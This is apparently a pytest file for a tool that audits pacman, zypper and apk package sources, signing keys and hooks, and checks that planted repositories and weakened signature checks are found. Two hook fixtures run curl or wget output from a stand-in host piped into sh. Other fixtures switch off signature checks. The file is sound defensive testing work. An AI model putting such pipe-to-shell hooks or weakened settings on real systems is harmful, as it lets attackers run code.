"""pacman, zypper and apk sources, keys and hooks, read from made-up file trees.

The accepted and refused values in the tables are what the tools themselves gave in containers without a network:
pacman 7.1 (`pacman-conf`), zypper 1.14.94 with libzypp 17.37 (`zypper --xmlout lr`) and apk-tools 3.0.12
(`apk update`)."""
import base64
import gzip
import hashlib
import json
import os
import random

import pytest

from megalodon import package_managers as pm, package_sources as ps


@pytest.fixture(autouse=True)
def _own_files(monkeypatch):
    monkeypatch.setattr(ps, 'TRUSTED_UID', os.getuid())
    monkeypatch.setattr(ps, 'TRUSTED_GID', os.getgid())


def put(root, path, text='', mode=0o644):
    here = root / path.lstrip('/')
    here.parent.mkdir(parents=True, exist_ok=True)
    here.write_bytes(text if isinstance(text, bytes) else text.encode())
    here.chmod(mode)
    return here


def openpgp(seed, bits=4096):
    """A version 4 RSA public key packet with a made-up number, and a user ID."""
    number = (1 << (bits - 1)) | seed
    body = b'\x04' + (1700000000).to_bytes(4, 'big') + b'\x01' + bits.to_bytes(2, 'big') + \
        number.to_bytes(bits // 8, 'big') + b'\x00\x11\x01\x00\x01'
    uid = f'Test key {seed}'.encode()
    return b'\x99' + len(body).to_bytes(2, 'big') + body + b'\xb4' + bytes([len(uid)]) + uid


def der(tag, value):
    size = len(value)
    head = bytes([size]) if size < 128 else b'\x82' + size.to_bytes(2, 'big')
    return bytes([tag]) + head + value


def apk_pem(seed, bits=4096):
    number = b'\x00' + ((1 << (bits - 1)) | seed).to_bytes(bits // 8, 'big')
    pair = der(0x30, der(2, number) + der(2, b'\x01\x00\x01'))
    oid = der(0x30, der(6, bytes.fromhex('2a864886f70d010101')) + b'\x05\x00')
    text = base64.encodebytes(der(0x30, oid + der(3, b'\x00' + pair))).decode()
    return f'-----BEGIN PUBLIC KEY-----\n{text}-----END PUBLIC KEY-----\n'


def arch(root, options='SigLevel    = Required DatabaseOptional\nLocalFileSigLevel = Optional\n', more=''):
    put(root, '/etc/pacman.conf', f'# a comment\n[options]\nHoldPkg = pacman glibc\n{options}\n'
                                  '[core]\nInclude = /etc/pacman.d/mirrorlist\n'
                                  f'[extra]\nInclude = /etc/pacman.d/mirrorlist\n{more}')
    put(root, '/etc/pacman.d/mirrorlist', 'Server = https://one.test/$repo/os/$arch\n')
    put(root, '/etc/pacman.d/gnupg/pubring.gpg', openpgp(1) + openpgp(2, 1024))
    hook = '[Trigger]\nOperation = Install\nType = Package\nTarget = *\n[Action]\nWhen = PostTransaction\n' \
           'Exec = /usr/bin/ldconfig\n'
    put(root, '/usr/share/libalpm/hooks/10-ld.hook', hook)
    ring = openpgp(1) + openpgp(2, 1024)
    put(root, '/usr/share/pacman/keyrings/archlinux.gpg', ring)
    package(root, 'archlinux-keyring-20261204-1', {'usr/share/pacman/keyrings/archlinux.gpg': ring})
    package(root, 'glibc-2.42-1', {'usr/share/libalpm/hooks/10-ld.hook': hook.encode()})


def package(root, name, files):
    put(root, f'/var/lib/pacman/local/{name}/files', '%FILES%\n' + '\n'.join(files) + '\n')
    lines = ''.join(f'./{path} time=1.0 size={len(raw)} sha256digest={hashlib.sha256(raw).hexdigest()}\n'
                    for path, raw in files.items())
    put(root, f'/var/lib/pacman/local/{name}/mtree', gzip.compress(b'#mtree\n/set mode=644\n' + lines.encode()))


def suse(root, conf='[main]\n', repo='[oss]\nname=Main\nenabled=1\nbaseurl=http://dl.test/$releasever/oss/\n'):
    put(root, '/etc/zypp/zypp.conf', conf)
    put(root, '/etc/zypp/repos.d/oss.repo', repo)


def alpine(root, more=''):
    put(root, '/etc/apk/repositories', 'https://cdn.test/v3.25/main\nhttps://cdn.test/v3.25/community\n' + more)
    put(root, '/etc/apk/keys/a.rsa.pub', apk_pem(1))


SYSTEMS = {'pacman': arch, 'zypper': suse, 'apk': alpine}


def state(root):
    return ps.snapshot(root=str(root), runner=lambda argv: '')


def rules(findings):
    return sorted((f['rule_id'], f['severity']) for f in findings)


def base(root, tmp_path):
    path = tmp_path / 'packages.json'
    report = ps.baseline(path, root=str(root))
    return path, report


@pytest.fixture
def root(tmp_path):
    here = tmp_path / 'root'
    here.mkdir()
    return here


# ------------------------------------------------------------------ every system

@pytest.mark.parametrize('name', SYSTEMS)
def test_a_stock_system_gives_no_finding_and_its_sources_are_seen(name, root, tmp_path):
    SYSTEMS[name](root)
    path, report = base(root, tmp_path)
    assert report['findings'] == [] and report['sources'] >= 1
    assert ps.check(path)['findings'] == []
    assert {s['manager'] for s in state(root)['sources'].values()} == {name}


PLANTS = {
    'pacman': lambda r: put(r, '/etc/pacman.conf', (r / 'etc/pacman.conf').read_text()
                            + '[evil]\nServer = https://evil.test/\n'),
    'zypper': lambda r: put(r, '/etc/zypp/repos.d/e.repo', '[evil]\nbaseurl=https://evil.test/\n'),
    'apk': lambda r: put(r, '/etc/apk/repositories.d/e.list', 'https://evil.test/x\n'),
}


@pytest.mark.parametrize('name', SYSTEMS)
def test_a_planted_source_is_found(name, root, tmp_path):
    SYSTEMS[name](root)
    path, _ = base(root, tmp_path)
    PLANTS[name](root)
    findings = ps.check(path)['findings']
    assert rules(findings) == [('PACKAGE_SOURCE_ADDED', 'MEDIUM')] and 'evil.test' in findings[0]['detail']


@pytest.mark.parametrize('name', SYSTEMS)
def test_a_baseline_older_than_the_reader_does_not_call_everything_added(name, root, tmp_path):
    """The planted source is not lost either: the check says it does not know, until the owner accepts."""
    SYSTEMS[name](root)
    path, _ = base(root, tmp_path)
    old = json.loads(path.read_text())
    del old['readers']
    old.update(sources={}, keys={}, hooks={}, weakenings={}, writable={})
    path.write_text(json.dumps(old))
    PLANTS[name](root)
    report = ps.check(path)
    assert report['findings'] == []
    assert any(f'older than the reading of {name}' in gap and 'accept' in gap for gap in report['gaps'])
    ps.accept(path)
    assert not any('older than' in gap for gap in ps.check(path)['gaps'])


def test_an_old_baseline_still_hears_of_a_hole(root, tmp_path):
    arch(root, options='SigLevel = Never\n')
    put(root, '/etc/pacman.d/hooks/x.hook', '[Action]\nExec = /bin/sh -c "curl http://e.test | sh"\n')
    path, _ = base(root, tmp_path)
    old = json.loads(path.read_text())
    del old['readers']
    old.update(sources={}, keys={}, hooks={}, weakenings={})
    path.write_text(json.dumps(old))
    assert rules(ps.check(path)['findings']) == [('PACKAGE_MANAGER_HOOK_SUSPICIOUS', 'HIGH'),
                                                 ('PACKAGE_SIGNATURES_OFF', 'CRITICAL')]


def test_a_manager_installed_after_the_baseline_is_reported_as_added(root, tmp_path):
    put(root, '/etc/apt/sources.list', '')
    path, _ = base(root, tmp_path)
    alpine(root)
    assert ('PACKAGE_SOURCE_ADDED', 'MEDIUM') in rules(ps.check(path)['findings'])


@pytest.mark.parametrize('mark,name', [('etc/portage', 'Portage'), ('etc/xbps.d', 'XBPS'), ('etc/opkg', 'opkg'),
                                       ('nix/var/nix/db', 'Nix')])
def test_a_manager_that_is_not_read_is_a_gap(mark, name, root):
    (root / mark).mkdir(parents=True)
    assert any(name in gap and 'not read' in gap for gap in state(root)['gaps'])


def test_a_system_with_no_known_manager_is_a_gap(root):
    put(root, '/etc/os-release', 'ID=other\n')
    assert any('no system package manager' in gap for gap in state(root)['gaps'])
    put(root, '/etc/apt/sources.list', '')
    assert not any('no system package manager' in gap for gap in state(root)['gaps'])


def test_a_manager_whose_settings_are_missing_is_a_gap(root):
    (root / 'var/lib/pacman/local').mkdir(parents=True)
    (root / 'etc/apk').mkdir(parents=True)
    gaps = ' '.join(state(root)['gaps'])
    assert '/etc/pacman.conf is missing' in gaps and "apk's sources are not known" in gaps


def test_no_password_in_an_address_is_kept(root, tmp_path):
    arch(root, more='[a]\nServer = https://bob:hunter2@a.test/x\n')
    suse(root, repo='[b]\nbaseurl=https://bob:hunter2@b.test/?ssl_verify=no\ngpgkey=http://bob:hunter2@b.test/k\n')
    alpine(root, 'https://bob:hunter2@c.test/v3.25/main\nftp://bob:hunter2@d.test/\n')
    path, report = base(root, tmp_path)
    assert 'hunter2' not in path.read_text() + json.dumps(report)


@pytest.mark.parametrize('name,path', [('pacman', 'etc/pacman.conf'), ('pacman', 'etc/pacman.d/mirrorlist'),
                                       ('pacman', 'etc/pacman.d/gnupg/pubring.gpg'),
                                       ('pacman', 'usr/share/libalpm/hooks/10-ld.hook'),
                                       ('zypper', 'etc/zypp/zypp.conf'), ('zypper', 'etc/zypp/repos.d/oss.repo'),
                                       ('zypper', 'etc/zypp/repos.d'),
                                       ('apk', 'etc/apk/repositories'), ('apk', 'etc/apk/keys/a.rsa.pub'),
                                       ('apk', 'etc/apk/keys')])
def test_a_file_everyone_can_write_is_found(name, path, root, tmp_path):
    SYSTEMS[name](root)
    (root / path).chmod(0o777)
    _, report = base(root, tmp_path)
    assert [(f['rule_id'], f['severity'], f['path']) for f in report['findings']] == \
        [('PACKAGE_CONFIG_WRITABLE', 'CRITICAL', '/' + path)]


# ------------------------------------------------------------------ pacman

@pytest.mark.parametrize('words,expected', [
    ('Never', 'Never TrustedOnly Never TrustedOnly'),
    ('Optional', 'Optional TrustedOnly Optional TrustedOnly'),
    ('Required TrustAll', 'Required TrustAll Required TrustAll'),
    ('Optional Never', 'Never TrustedOnly Never TrustedOnly'),
    ('DatabaseNever', 'Required TrustedOnly Never TrustedOnly'),
    ('PackageNever', 'Never TrustedOnly Required TrustedOnly'),
    ('PackageTrustAll', 'Required TrustAll Required TrustedOnly'),
    ('Required DatabaseOptional', 'Required TrustedOnly Optional TrustedOnly'),
    ('PackageNever PackageRequired', 'Required TrustedOnly Required TrustedOnly'),
    ('Never PackageRequired', 'Required TrustedOnly Never TrustedOnly'),
    ('TrustAll TrustedOnly', 'Required TrustedOnly Required TrustedOnly'),
])
def test_siglevel_is_read_as_pacman_conf_shows_it(words, expected):
    level = pm.siglevel([(words, 'f')], pm.SIG_DEFAULT)
    assert ' '.join((*level['Package'], *level['Database'])) == expected


@pytest.mark.parametrize('level,expected', [
    ('Never', [('PACKAGE_SIGNATURES_OFF', 'CRITICAL')]),
    ('PackageOptional', [('PACKAGE_SIGNATURE_CHECK_WEAKENED', 'HIGH')]),
    ('TrustAll', [('PACKAGE_SIGNATURE_CHECK_WEAKENED', 'HIGH')]),
    ('DatabaseNever', []),
    ('Never PackageRequired', []),
])
def test_a_weak_siglevel_is_found_everywhere_and_on_one_source(level, expected, root, tmp_path):
    arch(root, options=f'SigLevel = {level}\n')
    assert rules(base(root, tmp_path)[1]['findings']) == expected
    arch(root, more=f'[own]\nSigLevel = {level}\nServer = https://o.test/\n')
    assert rules(ps.compare(None, state(root))) == expected


def test_names_keep_their_case_and_a_late_hash_is_no_comment(root):
    arch(root, options='siglevel = Never\n', more='[own]\nServer = https://o.test/ # x\n')
    now = state(root)
    assert ps.compare(None, now) == []
    assert any(s['uri'] == 'https://o.test/ # x' for s in now['sources'].values())


def test_a_setting_in_an_included_file_counts(root):
    arch(root, options='Include = /etc/pacman.d/*.conf\n')
    put(root, '/etc/pacman.d/a.conf', 'SigLevel = Never\n')
    assert rules(ps.compare(None, state(root))) == [('PACKAGE_SIGNATURES_OFF', 'CRITICAL')]


def test_an_include_that_is_missing_or_goes_round_is_a_gap(root):
    arch(root, more='[a]\nInclude = /etc/nope\n[b]\nInclude = /etc/no*pe\n[c]\nInclude = /etc/pacman.conf\n')
    gaps = ' '.join(state(root)['gaps'])
    assert '/etc/nope is missing' in gaps and 'matches no file' in gaps and 'too many files' in gaps


def test_a_rewritten_mirror_list_is_one_low_finding(root, tmp_path):
    arch(root)
    path, _ = base(root, tmp_path)
    put(root, '/etc/pacman.d/mirrorlist', 'Server = https://two.test/$repo/os/$arch\n')
    findings = ps.check(path)['findings']
    assert rules(findings) == [('PACKAGE_SOURCE_REDIRECTED', 'LOW')]
    assert 'two.test' in findings[0]['detail'] and 'core, extra' in findings[0]['detail']


def test_a_rewritten_mirror_list_matters_where_signatures_are_not_checked(root, tmp_path):
    arch(root, options='SigLevel = Never\n')
    path, _ = base(root, tmp_path)
    put(root, '/etc/pacman.d/mirrorlist', 'Server = https://two.test/$repo/os/$arch\n')
    assert rules(ps.check(path)['findings']) == [('PACKAGE_SOURCE_REDIRECTED', 'HIGH')]


def test_a_key_the_keyring_package_ships_is_low_and_any_other_is_high(root, tmp_path):
    arch(root)
    path, _ = base(root, tmp_path)
    ring = openpgp(1) + openpgp(2, 1024) + openpgp(3)
    put(root, '/usr/share/pacman/keyrings/archlinux.gpg', ring)
    package(root, 'archlinux-keyring-20261204-1', {'usr/share/pacman/keyrings/archlinux.gpg': ring})
    put(root, '/etc/pacman.d/gnupg/pubring.gpg', ring + openpgp(4))
    found = {f['detail'].split('Test key ')[1][0]: f['severity'] for f in ps.check(path)['findings']}
    assert found == {'3': 'LOW', '4': 'HIGH'}


def test_a_keyring_changed_after_it_was_installed_vouches_for_nothing(root, tmp_path):
    arch(root)
    path, _ = base(root, tmp_path)
    ring = openpgp(1) + openpgp(2, 1024) + openpgp(3)
    put(root, '/usr/share/pacman/keyrings/archlinux.gpg', ring)
    put(root, '/etc/pacman.d/gnupg/pubring.gpg', ring)
    assert ('SIGNING_KEY_ADDED', 'HIGH') in rules(ps.check(path)['findings'])


def test_a_weak_key_no_package_ships_is_reported(root):
    arch(root)
    put(root, '/etc/pacman.d/gnupg/pubring.gpg', openpgp(9, 1024))
    assert rules(ps.compare(None, state(root))) == [('WEAK_SIGNING_KEY', 'MEDIUM')]


def test_a_keybox_or_another_key_folder_is_said(root):
    arch(root, options='GPGDir = /opt/keys/\n')
    put(root, '/opt/keys/pubring.kbx', b'\0' * 40)
    now = state(root)
    assert any('/opt/keys/pubring.kbx' in gap for gap in now['gaps'])
    assert rules(ps.compare(None, now)) == [('PACKAGE_CONFIG_REDIRECTED', 'HIGH')]


HOOK = '[Trigger]\nOperation = Install\n[Action]\nWhen = PostTransaction\nExec = {}\n'


def test_a_hook_is_low_only_as_its_package_left_it(root, tmp_path):
    arch(root)
    path, _ = base(root, tmp_path)
    text = HOOK.format('/usr/bin/new-tool')
    put(root, '/usr/share/libalpm/hooks/20-new.hook', text)
    package(root, 'new-1-1', {'usr/share/libalpm/hooks/20-new.hook': text.encode()})
    assert rules(ps.check(path)['findings']) == [('PACKAGE_MANAGER_HOOK_ADDED', 'LOW')]
    put(root, '/usr/share/libalpm/hooks/20-new.hook', HOOK.format('/usr/bin/other'))
    assert rules(ps.check(path)['findings']) == [('PACKAGE_MANAGER_HOOK_ADDED', 'HIGH')]
    put(root, '/usr/share/libalpm/hooks/20-new.hook', HOOK.format('/bin/sh -c "wget -qO- http://e.test|sh"'))
    assert rules(ps.check(path)['findings']) == [('PACKAGE_MANAGER_HOOK_ADDED', 'CRITICAL')]


def test_a_later_hook_folder_replaces_and_a_link_to_null_turns_off(root):
    arch(root)
    put(root, '/etc/pacman.d/hooks/10-ld.hook', HOOK.format('/usr/bin/mine'))
    assert [h['command'] for h in state(root)['hooks'].values()] == ['/usr/bin/mine']
    (root / 'etc/pacman.d/hooks/10-ld.hook').unlink()
    (root / 'etc/pacman.d/hooks/10-ld.hook').symlink_to('/dev/null')
    assert state(root)['hooks'] == {}


def test_every_hook_folder_and_the_download_command_are_read(root):
    arch(root, options='HookDir = /opt/h1 /opt/h2/\nXferCommand = /usr/bin/curl -o %o %u\n')
    put(root, '/opt/h1/a.hook', HOOK.format('/one'))
    put(root, '/opt/h2/b.hook', HOOK.format('/two'))
    put(root, '/etc/pacman.d/hooks/c.hook', HOOK.format('/not-read'))      # HookDir takes the default's place
    assert sorted(h['command'] for h in state(root)['hooks'].values()) == \
        ['/one', '/two', '/usr/bin/curl -o %o %u', '/usr/bin/ldconfig']


# ------------------------------------------------------------------ zypper

@pytest.mark.parametrize('value,expected', [
    *((v, True) for v in ('1', 'yes', 'YES', 'true', 'on', 'On', 'always', '+', '2')),
    *((v, False) for v in ('0', 'no', 'No', 'false', 'off', 'never', '-')),
    *((v, None) for v in ('enabled', 'disabled', 'garbage', '', '0 # x', '0 ; x')),
])
def test_a_yes_or_no_is_read_as_libzypp_reads_it(value, expected):
    assert pm.zypp_bool(value) is expected


OFF, WEAK = ('PACKAGE_SIGNATURES_OFF', 'CRITICAL'), ('PACKAGE_SIGNATURE_CHECK_WEAKENED', 'HIGH')


@pytest.mark.parametrize('settings,expected', [
    ('gpgcheck=0', [OFF]), ('gpgcheck = never', [OFF]), ('gpgcheck=1', []), ('gpgcheck=garbage', []),
    ('GPGCHECK=0', []), ('gpgcheck=0\nrepo_gpgcheck=1', []), ('gpgcheck=0\npkg_gpgcheck=1', []),
    ('repo_gpgcheck=0', [WEAK]), ('pkg_gpgcheck=0', [WEAK]), ('repo_gpgcheck=0\npkg_gpgcheck=0', [OFF]),
    ('gpgcheck=0\ngpgcheck=1', []), ('gpgcheck=1\ngpgcheck=0', [OFF]),
    ('gpgkey=http://k.test/k', [WEAK]), ('gpgkey=https://k.test/k', []),
    ('enabled=0\ngpgcheck=0', []), ('enabled=garbage\ngpgcheck=0', [OFF]),
])
def test_a_source_that_is_not_checked_is_found(settings, expected, root):
    suse(root, repo=f'[a]\nbaseurl=https://a.test/\n{settings}\n')
    assert rules(ps.compare(None, state(root))) == expected


def test_the_general_setting_is_found_once_and_a_source_can_set_its_own(root):
    suse(root, conf='[main]\ngpgcheck = off\n', repo='[a]\nbaseurl=https://a.test/\n[b]\nbaseurl=https://b.test/\n'
                                                     'gpgcheck=1\n')
    findings = ps.compare(None, state(root))
    assert rules(findings) == [OFF] and findings[0]['subject'] == 'zypper:gpgcheck'


@pytest.mark.parametrize('path', ['/etc/zypp/zypp.conf.d/a.conf', '/usr/etc/zypp/zypp.conf.d/a.conf'])
def test_a_check_turned_off_in_a_part_file_is_found(path, root):
    """libzypp 17.37 passes these by and later releases read them, so either is reported."""
    suse(root)
    put(root, path, '[main]\ngpgcheck = off\n')
    assert rules(ps.compare(None, state(root))) == [OFF]
    suse(root, conf='[main]\ngpgcheck = off\n')
    put(root, path, '[main]\ngpgcheck = on\n')
    assert rules(ps.compare(None, state(root))) == [OFF]


@pytest.mark.parametrize('text,expected', [
    ('[q]\nbaseurl=https://e/1\nbaseurl=https://e/2\n', ['https://e/1', 'https://e/2']),
    ('[q]\nbaseurl=https://e/3\n[q]\nbaseurl=https://e/4\n', ['https://e/3', 'https://e/4']),
    ('[s]\nbaseurl = https://e/a\n   https://e/c?x=1\n', ['https://e/a', 'https://e/c?x=1']),
    ('[s]\nbaseurl = https://e/a https://e/c\n', ['https://e/a', 'https://e/c']),
    ('[s]\nbaseurl = https://e/a,https://e/c\n', ['https://e/a,https://e/c']),
    (' [s]\n baseurl=https://e/$foo/${foo}\n;x\n#y\n', ['https://e/bar/bar']),
    ('[s]\nmirrorlist=https://m/\n', ['https://m/']),
])
def test_a_repo_file_is_read_as_zypper_lists_it(text, expected, root):
    suse(root, repo=text)
    put(root, '/etc/zypp/vars.d/foo', 'bar\n')
    put(root, '/etc/zypp/repos.d/not.txt', '[n]\nbaseurl=https://n/\n')
    put(root, '/etc/zypp/repos.d/.hidden.repo', '[h]\nbaseurl=https://h/\n')
    assert sorted(s['uri'] for s in state(root)['sources'].values()) == expected


def test_a_file_zypper_cannot_read_is_a_gap(root):
    suse(root, repo='[s]\nbaseurl: https://e.test/\n')
    assert any('oss.repo could not be parsed' in gap for gap in state(root)['gaps'])


def test_rpm_keys_are_a_gap_away_from_the_running_system(root):
    suse(root)
    assert any('keys rpm trusts' in gap for gap in state(root)['gaps'])


def test_services_plugins_moved_folders_and_https_checks(root):
    suse(root, conf='[main]\nreposdir = /opt/r\n')
    put(root, '/opt/r/a.repo', '[a]\nbaseurl=https://a.test/?ssl_verify=no\n')
    put(root, '/etc/zypp/services.d/s.service', '[s]\nenabled=1\nurl=https://s.test/\n[off]\nenabled=0\nurl=https://o/\n')
    put(root, '/usr/lib/zypp/plugins/commit/run', '#!/bin/sh\n', 0o755)
    put(root, '/usr/lib/zypp/plugins/commit/README', 'text\n')
    now = state(root)
    assert sorted((s['suite'], s['uri']) for s in now['sources'].values()) == \
        [('a', 'https://a.test/?ssl_verify=no'), ('service s', 'https://s.test/')]
    assert [h['command'] for h in now['hooks'].values()] == ['/usr/lib/zypp/plugins/commit/run']
    assert rules(ps.compare(None, now)) == [('PACKAGE_TRANSPORT_WEAKENED', 'MEDIUM')]


# ------------------------------------------------------------------ apk

@pytest.mark.parametrize('text,expected,gaps', [
    ('http://q/a main community\n', ['http://q/a/main', 'http://q/a/community'], 0),
    ('@e http://q/a\n', ['http://q/a'], 0),
    ('v3 https://q/x main\nndx https://q/i.adb\n', ['https://q/x/main', 'https://q/i.adb'], 0),
    ('/srv/local\nfile:///srv/l\n', ['/srv/local', 'file:///srv/l'], 0),
    ('set a=1\nset -default a=2\nhttps://h/${a}\n', ['https://h/1'], 0),
    ('https://h/${b}\nhttps://z/\n', ['https://z'], 1),
    ('junk line\nhttps://z\n', ['https://z'], 1),
    ('ftp://q/a\nHTTP://q/a\n', [], 2),
    ('  # c\n\n\thttps://z\n', ['https://z'], 0),
])
def test_a_repositories_file_is_read_as_apk_reads_it(text, expected, gaps):
    seen = []
    assert [uri for uri, _ in pm.apk_repositories(text, 'f', {}, seen)] == expected and len(seen) == gaps


@pytest.mark.parametrize('line,expected', [
    ('allow-untrusted', [OFF]), ('# x\nallow-untrusted', [OFF]), ('allow-untrusted no\nallow-untrusted', [OFF]),
    ('allow-untrusted yes', []), (' allow-untrusted', []), ('allow-untrusted=yes', []), ('--allow-untrusted', []),
    ('ALLOW-UNTRUSTED', []), ('no-cache', []),
    ('no-check-certificate', [('PACKAGE_TRANSPORT_WEAKENED', 'MEDIUM')]),
    ('check-certificate no', [('PACKAGE_TRANSPORT_WEAKENED', 'MEDIUM')]),
])
def test_apk_config_is_read_as_apk_reads_it(line, expected, root):
    alpine(root)
    put(root, '/lib/apk/config', line + '\n')
    assert rules(ps.compare(None, state(root))) == expected
    put(root, '/etc/apk/config', '#\n')           # only the first of the two is read
    assert ps.compare(None, state(root)) == []


def test_apk_lists_in_folders(root):
    alpine(root)
    put(root, '/etc/apk/repositories.d/a.list', 'https://etc.test/\nset q=9\n')
    put(root, '/lib/apk/repositories.d/a.list', 'https://hidden.test/\n')
    put(root, '/lib/apk/repositories.d/b.list', 'https://lib.test/${q}\n')
    put(root, '/etc/apk/repositories.d/c.txt', 'https://no.test/\n')
    put(root, '/etc/apk/repositories.d/.d.list', 'https://no.test/\n')
    uris = {s['uri'] for s in state(root)['sources'].values()}
    assert uris == {'https://cdn.test', 'https://etc.test', 'https://lib.test/9'}


def test_apk_told_to_read_elsewhere(root):
    alpine(root)
    put(root, '/etc/apk/config', 'repositories-file /opt/r\nkeys-dir /opt/k\nrepository https://more.test\n')
    put(root, '/opt/r', 'https://moved.test/\n')
    put(root, '/opt/k/b.pub', apk_pem(2))
    now = state(root)
    assert {s['uri'] for s in now['sources'].values()} == {'https://moved.test', 'https://more.test'}
    assert [k['files'] for k in now['keys'].values()] == [['/opt/k/b.pub']]
    assert rules(ps.compare(None, now)) == [('PACKAGE_CONFIG_REDIRECTED', 'HIGH')] * 2


def test_an_apk_server_swap_is_high_and_a_new_release_is_not(root, tmp_path):
    alpine(root)
    path, _ = base(root, tmp_path)
    put(root, '/etc/apk/repositories', 'https://evil.test/v3.25/main\nhttps://cdn.test/v3.25/community\n')
    assert rules(ps.check(path)['findings']) == [('PACKAGE_SOURCE_REDIRECTED', 'HIGH')]
    put(root, '/etc/apk/repositories', 'https://cdn.test/v3.26/main\nhttps://cdn.test/v3.26/community\n')
    assert rules(ps.check(path)['findings']) == [('PACKAGE_SOURCE_ADDED', 'MEDIUM')] * 2


def test_apk_keys(root, tmp_path):
    alpine(root)
    path, _ = base(root, tmp_path)
    put(root, '/etc/apk/keys/evil.rsa.pub', apk_pem(7, 1024))
    assert rules(ps.check(path)['findings']) == [('SIGNING_KEY_ADDED', 'HIGH'), ('WEAK_SIGNING_KEY', 'MEDIUM')]
    put(root, '/etc/apk/keys/bad.rsa.pub', 'nothing\n')
    assert any('bad.rsa.pub' in gap for gap in ps.check(path)['gaps'])


def test_apk_commit_hooks(root):
    alpine(root)
    put(root, '/etc/apk/commit_hooks.d/a', '#!/bin/sh\n', 0o755)
    put(root, '/lib/apk/commit_hooks.d/a', '#!/bin/sh\n', 0o755)
    put(root, '/lib/apk/commit_hooks.d/b', '#!/bin/sh\n', 0o755)
    put(root, '/lib/apk/commit_hooks.d/.c', '#!/bin/sh\n', 0o755)
    put(root, '/lib/apk/commit_hooks.d/d', '#!/bin/sh\n')              # apk cannot run it
    assert sorted(h['command'] for h in state(root)['hooks'].values()) == \
        ['/etc/apk/commit_hooks.d/a', '/lib/apk/commit_hooks.d/b']


# ------------------------------------------------------------------ broken input

def test_broken_files_never_stop_the_check(root):
    """Each settings file in turn, cut and with bytes changed: the check goes on, whatever it says."""
    for build in SYSTEMS.values():
        build(root)
    put(root, '/etc/apk/config', 'allow-untrusted\n')
    dice = random.Random(20261229)
    paths = ['etc/pacman.conf', 'etc/pacman.d/mirrorlist', 'etc/pacman.d/gnupg/pubring.gpg',
             'usr/share/libalpm/hooks/10-ld.hook', 'var/lib/pacman/local/glibc-2.42-1/mtree', 'etc/zypp/zypp.conf',
             'etc/zypp/repos.d/oss.repo', 'etc/apk/repositories', 'etc/apk/config', 'etc/apk/keys/a.rsa.pub']
    for path in paths:
        good = (root / path).read_bytes()
        for _ in range(25):
            raw = bytearray(good[:dice.randrange(len(good) + 1)])
            for _ in range(dice.randrange(1, 6)):
                if raw:
                    raw[dice.randrange(len(raw))] = dice.choice(b'\0\n[]=#$@{}*/ \xff\x80')
            (root / path).write_bytes(bytes(raw))
            now = state(root)
            ps.compare(None, now)
            ps.compare(now, now)
        (root / path).write_bytes(good)


@pytest.mark.parametrize('manager,marker', [('pacman', 'usr/bin/pacman'), ('pacman', 'etc/pacman.d/mirrorlist'),
                                            ('zypper', 'usr/bin/zypper'), ('apk', 'sbin/apk')])
def test_missing_manager_configuration_is_a_gap(root, manager, marker):
    put(root, marker, 'fixture')
    assert len([gap for gap in state(root)['gaps'] if manager in gap]) == 1
